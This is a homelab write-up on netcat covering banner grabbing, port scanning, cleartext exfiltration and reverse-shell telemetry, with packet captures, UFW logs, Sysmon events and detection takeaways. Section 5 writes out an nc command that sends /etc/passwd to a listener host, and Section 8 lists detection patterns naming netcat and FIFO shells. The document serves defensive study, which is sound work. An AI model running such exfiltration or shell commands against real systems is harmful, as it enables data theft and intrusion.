# Lab 01 — Netcat Internals, Raw Protocols & Host/Network Telemetry

**Date:** 2026-11-29  
**Baseline:** [00 — Isolated VirtualBox Lab Baseline](00-lab-baseline-setup.md) (`01-baseline-clean`, `01-win-baseline`)  
**Scope:** Arch Host (`192.168.56.1`) ↔ `dmz-web-01` (`192.168.56.10`) & `win-client-01` (`192.168.56.20`)  
**MITRE ATT&CK:** `T1046` (Network Service Discovery), `T1048.003` (Exfiltration Over Unencrypted Non-C2 Protocol), `T1059.004` (Unix Shell)

---

## 1. Execution & Telemetry Matrix

| Experiment | Activity Simulated | Captured Wire / Host Artifacts | Defensive Detection Signal |
| :--- | :--- | :--- | :--- |
| **1.1 Service Fingerprinting** | Passive banner grabs (`21`, `22`) & manual `HEAD / HTTP/1.1` (`80`) | `vsFTPd 3.0.5`, `OpenSSH_10.2p1`, `nginx/1.28.3` observed cleartext in PCAP | Missing/anomalous `User-Agent` and raw L7 probes in web/NSM logs |
| **1.2 TCP Connect Scan & UFW** | `nc -zvn` across ports `20–25` & `80` (before/after UFW) | `SYN/SYN-ACK/ACK/FIN` (open), `RST-ACK` (closed), 3× `SYN` timeout (UFW `DROP`) | Kernel `[UFW BLOCK] IN=enp0s3` bursts on sequential `DPT` |
| **1.3 Cleartext File Transfer** | Raw TCP socket transfer of `/etc/passwd` over port `9001` | 4 dropped initial `SYN`s (host FW), then full 36-line `/etc/passwd` cleartext in PCAP | DPI / Suricata alert on cleartext sensitive file patterns over non-standard ports |
| **1.4 Outbound Interactive Shell** | Cleartext shell session over TCP port `4444` (`dmz-web-01` → Arch) | Full command + stdout + stderr (`id`, `hostname`, `uname -a`) readable in PCAP | Strict egress allowlisting (`ufw default deny outgoing`) & process-to-socket triage |
| **1.5 Windows Endpoint Probe** | Outbound TCP probe from `powershell.exe` (`win-client-01` → `.1:4444`) | **Sysmon Event ID 3** (`PID 5676`, `192.168.56.20:49686` → `192.168.56.1:4444`) | SIEM alert on scripting interpreter (`powershell.exe`) initiating outbound non-HTTP TCP |

---

## 2. Internals Primer: Why Netcat Works

Unix treats network sockets as standard file descriptors alongside `stdin` (`FD 0`), `stdout` (`FD 1`), and `stderr` (`FD 2`). Netcat bridges terminal I/O directly to a Layer 4 TCP/UDP socket (`FD 3`) without parsing or validating Layer 7 protocols:

```text
[ stdin (FD 0)  ] ──▶ [ nc / ncat ] ──▶ [ Socket (FD 3) ] ──▶ [ Remote Peer ]
[ stdout (FD 1) ] ◀── [ nc / ncat ] ◀── [ Socket (FD 3) ] ◀── [ Remote Peer ]
```

* **Client Mode (`nc <IP> <PORT>`):** Calls `socket()` → `connect()` (active TCP open, sends `SYN`).
* **Listener Mode (`nc -l <PORT>`):** Calls `socket()` → `bind()` → `listen()` → `accept()` (passive open).
* **Lab Implementations:** `dmz-web-01` runs `openbsd-netcat` (supports `-C` for CRLF `\r\n`, omits `-e`), while the Arch host runs `ncat 7.993` (Nmap implementation supporting `-lvnp` and `--ssl`).
* **Flag Discipline:** Pair `-n` (skip reverse DNS lookups to eliminate lag and DNS noise) with `-w <sec>` (explicit timeout when hitting silent firewall `DROP` rules).

---

## 3. Experiment 1.1 — Banner Grabbing & Raw HTTP (`nc -nvC`)

### Observed Service Banners (Wire Capture — `lab01_banner.pcap`)
On server-first protocols (`FTP` and `SSH`), the service immediately transmits its version string in cleartext right after the TCP 3-way handshake completes—before any encryption or authentication begins:

```text
# Port 21/TCP (vsftpd)
220 (vsFTPd 3.0.5)

# Port 22/TCP (OpenSSH)
SSH-2.0-OpenSSH_10.2p1 Ubuntu-2ubuntu3.2
```

### Observed Raw HTTP/1.1 Probe (Port `80/TCP`)
Because HTTP is client-first, `nc -nvC 192.168.56.10 80` waits until a valid request and trailing CRLF blank line (`\r\n\r\n`) are transmitted:

```http
HEAD / HTTP/1.1
Host: 192.168.56.10

HTTP/1.1 200 OK
Server: nginx/1.28.3 (Ubuntu)
Date: Sun, 29 Nov 2026 11:56:51 GMT
Content-Type: text/html
Content-Length: 615
Last-Modified: Sun, 29 Nov 2026 09:01:48 GMT
Connection: keep-alive
ETag: "6b0be9fc-267"
Accept-Ranges: bytes
```

> **Field Note — Avoiding SSH Feedback Loops in `tcpdump`:**  
> Running `tcpdump -A` on `port 22` inside an active SSH session caused an infinite feedback storm (`387,521` packets captured; `281,151` dropped by kernel) as `sshd` encrypted and retransmitted `tcpdump`'s own terminal output back across port `22`.  
> **Fix:** Dynamically exclude the active SSH client ephemeral port using `$SSH_CONNECTION` or capture silently to disk via `-w`:
> ```bash
> MY_SSH_PORT=$(echo $SSH_CONNECTION | awk '{print $2}')
> sudo tcpdump -i enp0s3 -nn -w lab01_banner.pcap "host 192.168.56.1 and (port 21 or port 22 or port 80) and not port $MY_SSH_PORT"
> ```

---

## 4. Experiment 1.2 — TCP Connect Scan (`nc -zvn`) & Firewall `DROP` Behavior

### Phase A: Open vs. Closed Ports (UFW Inactive)
```bash
nc -zvn -w 1 192.168.56.10 20-25
```
```text
nc: connect to 192.168.56.10 port 20 (tcp) failed: Connection refused
Connection to 192.168.56.10 21 port [tcp/*] succeeded!
Connection to 192.168.56.10 22 port [tcp/*] succeeded!
nc: connect to 192.168.56.10 port 23 (tcp) failed: Connection refused
nc: connect to 192.168.56.10 port 24 (tcp) failed: Connection refused
nc: connect to 192.168.56.10 port 25 (tcp) failed: Connection refused
```

* **Open (`21`, `22`):** Completes full 3-way handshake (`SYN` → `SYN-ACK` → `ACK`), then closes immediately with `FIN-ACK` (`-z` Zero-I/O mode). Because the handshake completes, application daemons log the probe.
* **Closed (`20`, `23–25`):** Target kernel replies instantaneously with `RST-ACK`, surfacing as `Connection refused`.

### Phase B: Filtered Port Behavior (`ufw enable`, Port `80` Blocked)
After enabling UFW (`sudo ufw allow 22/tcp && sudo ufw logging on && sudo ufw enable`), probing port `80` switched from an instant refusal to a silent timeout:

```bash
nc -zvn -w 3 192.168.56.10 80
# nc: connect to 192.168.56.10 port 80 (tcp) timed out: Operation now in progress
```

**Wire Capture (`dmz-web-01` — 3 Retransmitted `SYN`s, Zero Replies, 0 Dropped):**
```text
12:05:26.081559 IP 192.168.56.1.55670 > 192.168.56.10.80: Flags [S], seq 3228248756, win 64240, options [mss 1460,sackOK,TS val 646606173 ecr 0,nop,wscale 10], length 0
3 packets captured | 3 packets received by filter | 0 packets dropped by kernel
```

**Kernel Telemetry (`sudo journalctl -k -n 10 | grep "UFW BLOCK"`):**
```text
Nov 29 12:05:24 dmz-web-01 kernel: [UFW BLOCK] IN=enp0s3 OUT= MAC=08:00:27:84:a8:ad:0a:00:27:00:00:00:08:00 SRC=192.168.56.1 DST=192.168.56.10 LEN=60 TOS=0x00 PREC=0x00 TTL=64 ID=18364 DF PROTO=TCP SPT=55670 DPT=80 WINDOW=64240 RES=0x00 SYN URGP=0
Nov 29 12:05:25 dmz-web-01 kernel: [UFW BLOCK] IN=enp0s3 OUT= MAC=08:00:27:84:a8:ad:0a:00:27:00:00:00:08:00 SRC=192.168.56.1 DST=192.168.56.10 LEN=60 TOS=0x00 PREC=0x00 TTL=64 ID=18365 DF PROTO=TCP SPT=55670 DPT=80 WINDOW=64240 RES=0x00 SYN URGP=0
Nov 29 12:05:26 dmz-web-01 kernel: [UFW BLOCK] IN=enp0s3 OUT= MAC=08:00:27:84:a8:ad:0a:00:27:00:00:00:08:00 SRC=192.168.56.1 DST=192.168.56.10 LEN=60 TOS=0x00 PREC=0x00 TTL=64 ID=18366 DF PROTO=TCP SPT=55670 DPT=80 WINDOW=64240 RES=0x00 SYN URGP=0
```

---

## 5. Experiment 1.3 — Cleartext File Transfer / Exfiltration Simulation

### Execution
```bash
# Arch Host Listener (192.168.56.1)
ncat -lvnp 9001 > loot_passwd.txt

# dmz-web-01 Sender (192.168.56.10)
nc -nv -w 2 192.168.56.1 9001 < /etc/passwd
```

> **Troubleshooting Note — Stateful Host Firewall Directionality:**  
> Initial attempts timed out (`Operation now in progress`) despite `ncat` listening on `0.0.0.0:9001`, leaving 4 unanswered `SYN` packets at the start of `lab01_exfil.pcap`. Experiments 1.1–1.2 succeeded because the Arch host initiated outbound traffic (return packets allowed via conntrack), whereas Experiments 1.3–1.4 reversed direction with `dmz-web-01` sending inbound `SYN` packets to the host.  
> **Resolution:** Scoped inbound firewall rules strictly to the isolated `vboxnet0` interface (`192.168.56.0/24` → TCP `9001`, `4444`) while keeping public interfaces locked down.

### Captured Payload Excerpt (`lab01_exfil.pcap` / `loot_passwd.txt`)
All **36 account entries** transferred intact in cleartext within a single TCP data segment—immediately exposing local users, UIDs, and login shells to any passive network sensor:

```text
root:x:0:0:root:/root:/bin/bash
...
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
tcpdump:x:986:986:tcpdump:/nonexistent:/usr/sbin/nologin
ubuntu:x:1000:1000:092:/home/ubuntu:/bin/bash
sshd:x:983:65534:sshd user:/run/sshd:/usr/sbin/nologin
sysadmin:x:1001:1001:,,,:/home/sysadmin:/bin/bash
ftp:x:105:108:ftp daemon:/srv/ftp:/usr/sbin/nologin
```

---

## 6. Experiment 1.4 — Outbound Interactive Shell Telemetry & Egress Control

### Why Outbound Sessions Bypass Default Perimeter Rules
Inbound bind listeners are routinely blocked by perimeter ingress policies and NAT. When a compromised server initiates an **outbound** TCP session to an external listener, stateful firewalls without egress filtering treat it as a normal outgoing connection and permit bidirectional traffic through the state table. On systems with `openbsd-netcat` (no `-e` flag), a Named Pipe (`FIFO`) loop bridges shell `stdin`/`stdout`/`stderr` across the socket.

### Reconstructed Cleartext Session (`lab01_revshell.pcap`)
Inspecting the captured stream on TCP port `4444` reveals every operator keystroke, command output, and even `stderr` errors (`2>&1` confirmed by the `hostna,e` typo) traveling completely unencrypted:

```text
$ id
uid=1001(sysadmin) gid=1001(sysadmin) groups=1001(sysadmin),27(sudo),100(users)
$ hostna,e
/bin/sh: 2: hostna,e: not found
$ hostname
dmz-web-01
$ uname -a
Linux dmz-web-01 7.0.0-22-generic #22-Ubuntu SMP PREEMPT_DYNAMIC Mon May 25 15:54:34 UTC 2026 x86_64 GNU/Linux
```

### Mitigation — Strict Egress Allowlisting (`ufw`)
Applying a DMZ default-deny outbound policy restricts `dmz-web-01` strictly to required egress services (`53` DNS, `80/443` HTTP/S), blocking arbitrary outbound callbacks on port `4444` at the kernel netfilter layer:

```bash
sudo ufw default deny incoming
sudo ufw default deny outgoing
sudo ufw allow in 22/tcp
sudo ufw allow out 53
sudo ufw allow out 80,443/tcp
sudo ufw logging on
sudo ufw enable
```

---

## 7. Experiment 1.5 — Cross-OS Telemetry Check (`win-client-01`)

To validate endpoint network attribution on Windows, an outbound TCP probe was triggered from PowerShell on `win-client-01` (`192.168.56.20`) toward the Arch listener (`192.168.56.1:4444`):

```powershell
Test-NetConnection -ComputerName 192.168.56.1 -Port 4444
```

### Sysmon Event ID 3 (Network Connection)
```text
TimeCreated         : 11/29/2026 7:21:20 PM
Message             : Network connection detected:
                      RuleName: -
                      UtcTime: 2026-11-29 12:21:20.198
                      ProcessGuid: {92a2be7b-18b8-6b0c-8e00-000000000900}
                      ProcessId: 5676
                      Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
                      User: WIN-CLIENT-01\labuser
                      Protocol: tcp
                      Initiated: true
                      SourceIsIpv6: false
                      SourceIp: 192.168.56.20
                      SourceHostname: win-client-01
                      SourcePort: 49686
                      SourcePortName: -
                      DestinationIsIpv6: false
                      DestinationIp: 192.168.56.1
                      DestinationHostname: -
                      DestinationPort: 4444
                      DestinationPortName: -
```

![Sysmon Event ID 3 Proof](assets/lab01-sysmon-id3.png)
![Sysmon Event ID 3 Proof_NextSS](assets/lab01-sysmon-id3_2.png)

**Correlation Takeaway:** Sysmon ties the outbound socket (`192.168.56.20:49686` → `192.168.56.1:4444`) directly to `powershell.exe` (`PID 5676`) running under `WIN-CLIENT-01\labuser`—delivering process-level attribution that perimeter firewall logs alone cannot observe.

---

## 8. Detection Engineering Takeaways

* **Network Layer (Firewall / NSM):**
  * Correlate repeated `[UFW BLOCK]` logs from one `SRC` across sequential `DPT` values (`T1046`).
  * Enforce **strict egress allowlisting** on DMZ hosts; alert on any outbound `SYN` to non-standard ports (`4444`, `9001`).
  * Flag cleartext Unix account strings (`root:x:0:0:`) or interactive shell prompts (`uid=`, `/bin/sh:`) traversing non-encrypted high ports (`T1048.003`, `T1059.004`).
* **Endpoint Layer (Linux & Windows):**
  * **Linux:** Monitor `mkfifo` Named Pipe creation in `/tmp` or `/dev/shm` paired with `sh`/`nc` process chains, and verify active sockets via `ss -antp`.
  * **Windows:** Alert on **Sysmon Event ID 3** where scripting engines or LOLBins (`powershell.exe`, `cmd.exe`, `certutil.exe`) initiate outbound connections (`Initiated: true`) to uncommon ports or internal analyst/non-server hosts.
* **Post-Lab Teardown:** Extracted `.pcap` captures via `scp` for offline inspection, then restored `dmz-web-01` cleanly to cold snapshot `01-baseline-clean`.